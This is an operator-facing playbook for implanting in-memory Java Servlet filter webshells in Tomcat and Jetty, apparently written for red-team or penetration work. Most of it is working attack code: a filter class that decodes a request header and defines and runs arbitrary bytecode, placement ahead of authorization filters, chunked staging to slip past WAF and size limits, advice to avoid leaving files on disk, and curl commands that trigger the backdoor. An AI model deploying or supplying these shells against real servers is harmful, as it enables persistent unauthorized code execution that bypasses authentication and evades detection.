# Java Servlet-Filter Memory Shells — Field Playbook

## Scope and preconditions

| Requirement | Detail |
|---|---|
| Initial access | **Not provided by this technique.** You need a pre-existing way to load or register attacker-controlled code inside the target web application (RCE, deserialization, admin console, deployment endpoint, etc.). |
| Target | Java Servlet container: Tomcat / Jetty / any `Servlet` + `Filter` implementation |
| Container version matters | Namespace of the Servlet API differs by major version (see table below) |
| JVM | Any modern JVM with `java.lang.invoke.MethodHandles` (Java 7+); `defineClass` on `Lookup` is Java 9+ |
| Persistence character | In-memory only. Survives as long as the JVM/classloader lives; a redeploy or restart drops it. |
| Operator access | Ability to compile bytecode and get it into the app's classloader context |

Namespace mapping (verify before doing anything else):

| Container | Servlet API | Filter interface |
|---|---|---|
| Tomcat 9 and earlier | Servlet 4.0 (javax) | `javax.servlet.Filter` |
| Tomcat 10 / 10.1 / 11 | Servlet 5.0+ (jakarta) | `jakarta.servlet.Filter` |
| Jetty (Servlet 3.x–4.x) | javax | `javax.servlet.Filter` |
| Jetty (Servlet 5/6) | jakarta | `jakarta.servlet.Filter` |

A class compiled against the wrong namespace **will not** implement the interface the container expects. It must be compiled against the matching API or converted (e.g., bytecode rewriting from javax → jakarta).

---

## 1. Establish the target's Servlet API namespace

**When to use:** Before writing any filter code — a namespace mismatch silently produces a class that never registers.

**Actions**

1. Identify the container and version:
   ```bash
   curl -sI http://TARGET:8080/ | grep -iE 'server:|x-powered-by'
   ```
2. Enumerate JARs if you have filesystem or artifact access:
   ```bash
   find / -name 'servlet-api*.jar' -o -name 'jakarta.servlet-api*.jar' -o -name 'javax.servlet*.jar' 2>/dev/null
   ```
3. Confirm from the classpath:
   ```bash
   unzip -l tomcat/lib/servlet-api.jar | grep -i 'Filter.class'
   unzip -l tomcat/lib/jakarta.servlet-api*.jar | grep -i 'Filter.class'
   ```
4. Record the answer in your notes: `javax` or `jakarta`. Every subsequent compile step depends on it.

---

## 2. Confirm a filter registration path already exists

**When to use:** To decide between "add a new filter" and "replace an existing filter's class".

**Actions**

1. Enumerate existing filters and their order:
   ```bash
   curl -s http://TARGET:8080/manager/html/list 2>/dev/null | grep -i filter
   ```
2. From inside the application, dump the registered filters and their chain order:
   ```java
   FilterRegistration fr = (FilterRegistration) ctx.getServletContext()
       .getAttribute("org.springframework.web.filter.DelegatingFilterProxy");
   ```
   For plain containers, use `ServletContext.getFilterRegistrations()`:
   ```java
   for (Map.Entry<String, ? extends FilterRegistration> e :
        ctx.getServletContext().getFilterRegistrations().entrySet()) {
       System.out.println(e.getKey() + " -> " + e.getValue().getClassName());
   }
   ```
3. Prefer **replacing the class of an existing filter** over adding a new one. Container config (`web.xml`, `@WebFilter`, Spring `@Bean`, Jetty `web.xml`) may forbid adding filters dynamically, but a registered filter's *implementation class* is commonly replaceable.
4. Place your filter **first in the chain**. A filter at position 0 sees the request before every later filter and before the servlet/resource, so it can:
   - act on the shell header before any authorization filter runs,
   - inspect or short-circuit requests that later filters would block.

---

## 3. Build the filter shell class

**When to use:** You need a filter that reads one header, hands shell traffic to attacker code, and passes everything else down the chain.

**Actions**

1. Create the source. Use a single unambiguous header and a stable path prefix:
   ```java
   import java.io.*;
   import java.util.*;
   import javax.servlet.*;
   import javax.servlet.http.*;
   // For Tomcat 10+/Jetty Servlet 5+: swap to jakarta.servlet.* imports.

   public class HeaderFilter implements Filter {
       private static final String HDR = "X-Session-Id";

       public void init(FilterConfig cfg) throws ServletException { }

       public void doFilter(ServletRequest req, ServletResponse resp, FilterChain chain)
               throws IOException, ServletException {
           HttpServletRequest r = (HttpServletRequest) req;
           HttpServletResponse w = (HttpServletResponse) resp;
           String v = r.getHeader(HDR);
           if (v != null && v.length() > 0) {
               try {
                   byte[] body = java.util.Base64.getDecoder().decode(v);
                   ByteArrayInputStream in = new ByteArrayInputStream(body);
                   Class<?> c = load(in);
                   Object inst = c.getDeclaredConstructor().newInstance();
                   javax.servlet.http.HttpServlet hs = (javax.servlet.http.HttpServlet) inst;
                   hs.init(new SimpleCfg());
                   hs.service(r, w);
                   return;
               } catch (Throwable t) {
                   w.setStatus(500);
                   w.getWriter().write("err: " + t);
                   return;
               }
           }
           chain.doFilter(req, resp);
       }

       public void destroy() { }

       static Class<?> load(InputStream in) throws Exception {
           java.lang.invoke.MethodHandles.Lookup lk =
               MethodHandles.lookup();
           java.lang.invoke.MethodHandles.Lookup cl = lk.defineClass(in.readAllBytes());
           Class.forName(cl.lookupClass().getName(), true,
                         Thread.currentThread().getContextClassLoader());
           return cl.lookupClass();
       }
   }
   ```
2. For `jakarta.servlet.*` targets, compile the identical logic with the jakarta imports. Do not ship a javax build to a Tomcat 10+ instance.
3. The shell payload class must implement `javax.servlet.http.HttpServlet` (or the jakarta equivalent) if it is to receive the raw request/response.

---

## 4. Compile against the exact Servlet API

**When to use:** Immediately before deploying, to avoid `ClassCastException` / "not a filter" at registration.

**Actions**

1. Fetch the matching API jar from Maven Central when it is not on the host:
   ```bash
   # javax (Servlet 4.0) — Tomcat 9 and earlier
   curl -sO https://repo1.maven.org/maven2/javax/servlet/javax.servlet-api/4.0.1/javax.servlet-api-4.0.1.jar
   # jakarta (Servlet 5.0) — Tomcat 10+
   curl -sO https://repo1.maven.org/maven2/jakarta/servlet/jakarta.servlet-api/5.0.0/jakarta.servlet-api-5.0.0.jar
   ```
2. Compile with the correct classpath and target level matching the server JVM:
   ```bash
   javac -cp javax.servlet-api-4.0.1.jar --release 11 -d out HeaderFilter.java
   javac -cp jakarta.servlet-api-5.0.0.jar --release 17 -d out HeaderFilter.java
   ```
3. Verify the compiled type actually implements the container's `Filter`:
   ```bash
   javap -cp out:javax.servlet-api-4.0.1.jar HeaderFilter | head -20
   javap -cp out:jakarta.servlet-api-5.0.0.jar HeaderFilter | head -20
   ```
   Expect `implements javax.servlet.Filter` (or `jakarta.servlet.Filter`) in the output.
4. Package as a JAR if the registration mechanism expects an artifact:
   ```bash
   jar cf filter.jar -C out .
   ```

---

## 5. Register the filter at the head of the chain

**When to use:** You have compiled bytecode and need the container to instantiate it.

**Actions**

1. **Dynamic registration (Tomcat, from a ServletContext you can reach):**
   ```java
   FilterRegistration.Dynamic reg = ctx.addFilter("hdr", new HeaderFilter());
   reg.addMappingForUrlPatterns(
       java.util.EnumSet.of(jakarta.servlet.DispatcherType.REQUEST),
       false, "/*");
   ```
   Registering first requires adding the filter before others are added — otherwise it lands at the end of the chain and sits behind authorization filters.
2. **Declarative (Jetty/Tomcat `web.xml`):** add the `<filter>`/`<filter-mapping>` pair ahead of existing filters; Jetty honours document order when no `<!--<order>-->` is given.
3. **Replace an existing filter's implementation** when dynamic registration is blocked. Swap the class behind an already-registered filter name.
4. **Instrumented-container / agent approach** (if you can attach to the JVM): load the class into the web app's classloader:
   ```java
   ClassLoader cl = Thread.currentThread().getContextClassLoader();
   Class<?> c = cl.loadClass("HeaderFilter");
   ```
   and register it via the `ServletContext` obtained from `ServletContextHandler`.

**Preconditions:** the registration call must occur inside the web application's classloader scope; a filter loaded by a different loader will not see the app's `ServletContext`.

---

## 6. Staged class loading with numbered chunks

**When to use:** The transfer channel cannot carry a full class in one request (size caps, WAF, request-body limits). Split the class into ordered chunks, reassemble in memory, define it.

**Actions**

1. Split the compiled class into fixed-size chunks and number them:
   ```bash
   split -b 512 -d -a 4 out/HeaderFilter.class chunks/chunk_
   ls -1 chunks/
   ```
2. Deliver chunks in numeric order. The reported first-stage filter assembled a second class from numbered `.bin` chunks and passed its bytes to `MethodHandles.lookup().defineClass(bytes)`.
3. Reassemble in memory and define the class — do **not** write the class file to disk:
   ```java
   byte[] bytes = new byte[totalLen];
   // fill bytes from chunks in index order
   java.lang.invoke.MethodHandles.Lookup lk = MethodHandles.lookup();
   java.lang.invoke.MethodHandles.Lookup defined = lk.defineClass(bytes);
   ```
4. **Initialize explicitly.** `defineClass` alone does not initialize the class. Run the static initializer before use:
   ```java
   Class.forName(defined.lookupClass().getName(), true,
                 Thread.currentThread().getContextClassLoader());
   ```
5. **Constraints to satisfy:**
   - The defined class must be in the same package as the lookup class.
   - The lookup must hold package access to that package.
   - The bytecode must be compatible with the running JVM (class file version ≤ runtime version).
6. **Cleanup is cosmetic only.** Deleting the loader and the chunk files after initialization does not remove the already-loaded in-memory stage. The class is live in the JVM regardless of what you delete from disk.

---

## 7. Convert javax ↔ jakarta bytecode when the API mismatches

**When to use:** You only have a javax-compiled shell (or vice versa) and the target container uses the other namespace.

**Actions**

1. Detect the mismatch:
   ```bash
   javap -c -cp out HeaderFilter.class | grep -i 'servlet/Filter'
   ```
2. Rewrite the constant pool strings with a bytecode tool (e.g., `jarjar`/`ASM`/`Relocate`):
   ```bash
   # conceptual: rewrite javax/servlet/ -> jakarta/servlet/ in the class constant pool
   java -jar shade-relocate.jar \
     --from 'javax.servlet' --to 'jakarta.servlet' \
     out/HeaderFilter.class
   ```
3. Re-verify:
   ```bash
   javap -cp out:out jakarta.servlet.Filter 2>/dev/null
   javap -c -cp out HeaderFilter.class | grep -i 'servlet/Filter'
   ```
4. Prefer recompiling from source against the correct API jar whenever you have the source — rewriting is the fallback.

---

## 8. Validate the deployment

**When to use:** After registration, to confirm the filter is live, first in the chain, and actually evaluating the header.

**Actions**

1. Baseline: a request without the header must traverse the chain normally:
   ```bash
   curl -s -o /dev/null -w '%{http_code}\n' http://TARGET:8080/
   ```
2. Trigger with the header only; the response should differ markedly from baseline:
   ```bash
   curl -s -i -H 'X-Session-Id: <base64-of-shell-request>' http://TARGET:8080/
   ```
3. Confirm the shell is reachable at *any* path the filter maps (e.g. `/*`):
   ```bash
   curl -s -i -H 'X-Session-Id: <payload>' http://TARGET:8080/anything/at/all
   ```
4. Confirm chain position. A request that should be blocked by a downstream auth filter must still reach your filter — if it is blocked, your filter is behind that filter and must be moved to position 0.
5. Check server logs for filter-registration errors (`ClassNotFoundException`, `ClassCastException`, `ServletException`):
   ```bash
   tail -f /var/log/tomcat*/catalina.out | grep -iE 'filter|ClassCast|ClassNotFound'
   ```

---

## 9. Operational notes

| Concern | Guidance |
|---|---|
| Detection surface | A filter class resident in memory with no corresponding file on disk. Enumerate filters at runtime and compare against deployed artifacts. |
| Persistence | None across restart/redeploy by default. Assume the stage is lost on container recycle; re-stage from your external channel. |
| Cleanup | Unregistering the filter stops the code path but does not unload the class from the classloader. |
| Path mapping | Mapping to `/*` gives maximum reach but also maximal detection; mapping to a narrow prefix reduces noise. |
| Header choice | Use a header the upstream stack does not strip or normalize. Test end-to-end before assuming the header survives to the container. |
| Chunk staging | Numbered chunk files left on disk are evidence; delete them, but expect the in-memory stage to persist regardless. |

---

## 10. Report-writing checklist

- Container and Servlet API namespace identified (javax vs jakarta), with the evidence used.
- Initial access vector for code loading stated explicitly.
- Registration mechanism (dynamic, declarative, class replacement) and the chain position achieved.
- Whether staged/chunked class loading was used, and whether initialization was confirmed via `Class.forName`.
- Namespace conversion performed, if any.
- Cleanup performed and residual state (in-memory class) disclosed.
- Reference links omitted per output policy; cite only internal ticket/asset identifiers.
